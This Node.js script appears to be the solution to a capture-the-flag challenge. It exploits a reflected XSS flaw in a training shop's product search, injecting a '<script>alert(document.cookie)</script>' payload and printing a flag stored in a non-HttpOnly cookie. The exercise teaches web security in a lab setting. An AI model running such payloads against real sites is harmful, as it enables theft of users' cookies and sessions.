#!/usr/bin/env node
// Challenge 7 - Echo Echo: reflected XSS in the product search.
// The search heading prints the query unescaped, so a <script> payload runs in the
// browser and can read the non-HttpOnly "cm_loyalty" cookie that holds the flag.
// Usage: node solutions/07-echo-echo.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  const payload = '<script>alert(document.cookie)</script>';
  const res = await fetch(`${BASE}/products?q=${encodeURIComponent(payload)}`, { redirect: 'manual' });
  const html = await res.text();
  if (!html.includes(payload)) throw new Error('the payload was escaped: the page is not vulnerable');

  // In a browser the injected script reads document.cookie. Here we read the same
  // non-HttpOnly cookie from the response headers to print the captured flag.
  const loyalty = res.headers.getSetCookie().find((c) => c.startsWith('cm_loyalty='));
  if (!loyalty) throw new Error('loyalty cookie not found');
  console.log(decodeURIComponent(loyalty.split(';')[0].slice('cm_loyalty='.length)));
})().catch((e) => { console.error(e.message); process.exit(1); });
